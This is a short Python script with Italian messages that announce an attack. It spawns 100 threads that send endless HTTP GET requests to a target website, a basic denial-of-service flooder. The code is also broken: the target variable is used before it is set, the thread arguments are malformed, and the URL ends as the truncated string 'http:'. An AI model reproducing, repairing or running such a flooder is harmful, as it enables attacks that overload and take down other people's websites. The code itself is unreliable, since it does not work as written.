import threading
import requests 

count = 0

def call_site(url):
    global count
    while True:
        try:
            count += 1
            requests.get(url)
            print(f"Richiesta inviata a {url} (Esdrongo) tentativo {count}")

        except Exception as e:
            print(f"Errore erango: {e}")

num_threads = 100

print(f"Avvio attacco su {target_url} con {num_threads} thread")

for i in range(num_threads):
    t = threading.Thread(target=call_site, args=(target_url))
    t.daemon = True 
    t.start()

target_url = "http:"